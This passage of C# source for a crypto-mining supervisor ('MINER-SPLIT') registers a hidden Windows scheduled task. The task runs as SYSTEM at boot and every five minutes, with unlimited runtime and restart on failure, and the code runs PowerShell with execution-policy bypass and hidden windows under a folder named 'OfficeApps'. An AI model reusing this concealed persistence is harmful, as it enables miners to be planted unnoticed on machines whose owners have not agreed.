                "echo   The folder C:\\OfficeApps is still on disk. To delete it as well:\r\n" +
                "echo       rmdir /s /q C:\\OfficeApps\r\n" +
                "exit /b 0\r\n"), ascii);

            foreach (int pct in new int[] { 50, 70, 100 })
            {
                WriteIfChanged(Path.Combine(InstallDir, "SET-" + pct + ".bat"), Bat(
                    "powershell -NoProfile -ExecutionPolicy Bypass -File \"%~dp0set-power.ps1\" -Percent " + pct + "\r\n" +
                    "exit /b %ERRORLEVEL%\r\n"), ascii);
            }

            // Neutralize an old MINER-START.exe (v30) so accidentally running it
            // just relaunches MINER-SPLIT with the persisted config/mutex.
            try
            {
                string oldStart = Path.Combine(InstallDir, "MINER-START.exe");
                string me = Process.GetCurrentProcess().MainModule.FileName;
                if (File.Exists(oldStart) && !string.Equals(oldStart, me, StringComparison.OrdinalIgnoreCase))
                {
                    bool same = false;
                    try
                    {
                        FileInfo a = new FileInfo(oldStart);
                        FileInfo b = new FileInfo(me);
                        if (a.Length == b.Length)
                        {
                            byte[] ha, hb;
                            using (SHA256 sha = SHA256.Create())
                            {
                                using (FileStream fs = File.OpenRead(oldStart)) ha = sha.ComputeHash(fs);
                                using (FileStream fs = File.OpenRead(me)) hb = sha.ComputeHash(fs);
                            }
                            same = true;
                            for (int i = 0; i < ha.Length; i++) if (ha[i] != hb[i]) { same = false; break; }
                        }
                    }
                    catch { }
                    if (!same)
                    {
                        try
                        {
                            File.Copy(me, oldStart, true);
                            Log("replaced old MINER-START.exe with MINER-SPLIT " + Version);
                        }
                        catch (Exception ex) { Log("could not replace old MINER-START.exe (in use?): " + ex.Message); }
                    }
                }
            }
            catch { }
        }
        catch (Exception ex) { Log("WriteHelperFiles EX " + ex.Message); }
    }

    // ---- boot task --------------------------------------------------------
    static string TaskFilePath
    {
        get
        {
            string sys = Environment.GetEnvironmentVariable("SystemRoot");
            if (string.IsNullOrEmpty(sys)) sys = @"C:\Windows";
            return Path.Combine(sys, @"System32\Tasks\" + TaskName);
        }
    }

    static string BuildTaskXml(string exePath)
    {
        string start = DateTime.Now.ToString("yyyy-MM-ddTHH:mm:ss", CultureInfo.InvariantCulture);
        string x = System.Security.SecurityElement.Escape(exePath);
        StringBuilder sb = new StringBuilder();
        sb.Append("<?xml version=\"1.0\" encoding=\"UTF-16\"?>\r\n");
        sb.Append("<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\r\n");
        sb.Append("  <RegistrationInfo>\r\n");
        sb.Append("    <Description>Office Apps mining supervisor (MINER-SPLIT " + Version + ")</Description>\r\n");
        sb.Append("  </RegistrationInfo>\r\n");
        sb.Append("  <Triggers>\r\n");
        sb.Append("    <BootTrigger>\r\n");
        sb.Append("      <StartBoundary>" + start + "</StartBoundary>\r\n");
        sb.Append("      <Enabled>true</Enabled>\r\n");
        sb.Append("      <Delay>PT10S</Delay>\r\n");
        sb.Append("    </BootTrigger>\r\n");
        sb.Append("    <TimeTrigger>\r\n");
        sb.Append("      <Repetition>\r\n");
        sb.Append("        <Interval>PT5M</Interval>\r\n");
        sb.Append("        <StopAtDurationEnd>false</StopAtDurationEnd>\r\n");
        sb.Append("      </Repetition>\r\n");
        sb.Append("      <StartBoundary>" + start + "</StartBoundary>\r\n");
        sb.Append("      <Enabled>true</Enabled>\r\n");
        sb.Append("    </TimeTrigger>\r\n");
        sb.Append("  </Triggers>\r\n");
        sb.Append("  <Principals>\r\n");
        sb.Append("    <Principal id=\"Author\">\r\n");
        sb.Append("      <UserId>S-1-5-18</UserId>\r\n");
        sb.Append("      <RunLevel>HighestAvailable</RunLevel>\r\n");
        sb.Append("    </Principal>\r\n");
        sb.Append("  </Principals>\r\n");
        sb.Append("  <Settings>\r\n");
        sb.Append("    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>\r\n");
        sb.Append("    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>\r\n");
        sb.Append("    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>\r\n");
        sb.Append("    <AllowHardTerminate>true</AllowHardTerminate>\r\n");
        sb.Append("    <StartWhenAvailable>true</StartWhenAvailable>\r\n");
        sb.Append("    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>\r\n");
        sb.Append("    <IdleSettings>\r\n");
        sb.Append("      <StopOnIdleEnd>false</StopOnIdleEnd>\r\n");
        sb.Append("      <RestartOnIdle>false</RestartOnIdle>\r\n");
        sb.Append("    </IdleSettings>\r\n");
        sb.Append("    <AllowStartOnDemand>true</AllowStartOnDemand>\r\n");
        sb.Append("    <Enabled>true</Enabled>\r\n");
        sb.Append("    <Hidden>true</Hidden>\r\n");
        sb.Append("    <RunOnlyIfIdle>false</RunOnlyIfIdle>\r\n");
        sb.Append("    <WakeToRun>false</WakeToRun>\r\n");
        sb.Append("    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>\r\n");
        sb.Append("    <Priority>7</Priority>\r\n");
        sb.Append("    <RestartOnFailure>\r\n");
        sb.Append("      <Interval>PT1M</Interval>\r\n");
        sb.Append("      <Count>3</Count>\r\n");
        sb.Append("    </RestartOnFailure>\r\n");
        sb.Append("  </Settings>\r\n");
        sb.Append("  <Actions Context=\"Author\">\r\n");
        sb.Append("    <Exec>\r\n");
        sb.Append("      <Command>" + x + "</Command>\r\n");
        sb.Append("    </Exec>\r\n");
        sb.Append("  </Actions>\r\n");
        sb.Append("</Task>\r\n");
        return sb.ToString();
    }

    static bool RegisterTask(string exePath)
    {
        try
        {
            Directory.CreateDirectory(InstallDir);
            string xmlPath = Path.Combine(InstallDir, "task.xml");
            string xml = BuildTaskXml(exePath);
            try { File.WriteAllText(xmlPath, xml, Encoding.Unicode); } catch { WriteAtomic(xmlPath, xml, Encoding.Unicode); }

            string output;
            int rc = RunExitCapture("schtasks.exe", "/create /tn " + TaskName + " /xml \"" + xmlPath + "\" /f", out output, 30000);
            Log("RegisterTask xml rc=" + rc + (output.Trim().Length > 0 ? " out=" + CleanField(output.Trim()) : ""));

            if (rc != 0)
            {
                // legacy fallback: plain boot task + PowerShell settings patch
                string a = "/create /tn " + TaskName + " /tr \"\"" + exePath + "\"\" /sc onstart /ru SYSTEM /rl HIGHEST /f";
                string out2;
                int rc2 = RunExitCapture("schtasks.exe", a, out out2, 30000);
                Log("RegisterTask fallback rc=" + rc2 + (out2.Trim().Length > 0 ? " out=" + CleanField(out2.Trim()) : ""));
                if (rc2 != 0) return false;
                string script = Path.Combine(InstallDir, "task-restart.ps1");
                WriteIfChanged(script,
                    "$t = Get-ScheduledTask -TaskName '" + TaskName + "' -ErrorAction SilentlyContinue\r\n" +
                    "if ($t) {\r\n" +
                    "  $s = $t.Settings\r\n" +
                    "  $s.RestartCount = 3\r\n" +
                    "  $s.RestartInterval = 'PT1M'\r\n" +
                    "  $s.ExecutionTimeLimit = [TimeSpan]::Zero\r\n" +
                    "  $s.DisallowStartIfOnBatteries = $false\r\n" +
                    "  $s.StopIfGoingOnBatteries = $false\r\n" +
                    "  $s.StartWhenAvailable = $true\r\n" +
                    "  $s.MultipleInstances = 'IgnoreNew'\r\n" +
                    "  $s.Hidden = $true\r\n" +
                    "  Set-ScheduledTask -TaskName '" + TaskName + "' -Settings $s | Out-Null\r\n" +
                    "}\r\n", Encoding.ASCII);
                RunExit("powershell.exe", "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \"" + script + "\"");
            }

            bool ok = VerifyTask(exePath);
            if (!ok) Log("WARN task verification failed after registration (rc=" + rc + ")");
            return ok || rc == 0;
        }
        catch (Exception ex)
        {
            Log("RegisterTask EX " + ex.Message);
            return false;
        }
    }

    static bool VerifyTask(string exePath)
    {
        try
        {
            string f = TaskFilePath;
            if (!File.Exists(f)) return false;
            string x = null;
            for (int attempt = 0; attempt < 3 && x == null; attempt++)
            {
                try { x = File.ReadAllText(f); }
                catch { Thread.Sleep(150); }
            }
            // transient lock/read failure: do not tear down and re-create a healthy task
            if (x == null) return true;
            string exeName = Path.GetFileName(exePath);
            bool hasExe = x.IndexOf(exeName, StringComparison.OrdinalIgnoreCase) >= 0;
            bool hasSystem = x.IndexOf("S-1-5-18", StringComparison.OrdinalIgnoreCase) >= 0;
            bool hasNoLimit = x.IndexOf("PT0S", StringComparison.OrdinalIgnoreCase) >= 0;
            bool hasRestart = x.IndexOf("RestartOnFailure", StringComparison.OrdinalIgnoreCase) >= 0;
            return hasExe && hasSystem && hasNoLimit && hasRestart;
        }
        catch { return true; }
    }

    // ---- log pruning ------------------------------------------------------
    static void PruneOldLogs()
    {
        try
        {
            if (!Directory.Exists(LogsDir)) return;
            DateTime cutoff = DateTime.Now.AddDays(-PruneDays);
            int pruned = 0;
            foreach (string f in Directory.GetFiles(LogsDir, "*.log"))
            {
                try
                {
                    if (File.GetLastWriteTime(f) < cutoff)
                    {
                        File.Delete(f);
                        pruned++;
                    }
                }
                catch { }
            }
            if (pruned > 0) Log("pruned " + pruned + " log file(s) older than " + PruneDays + " days");
        }
        catch { }
    }
}
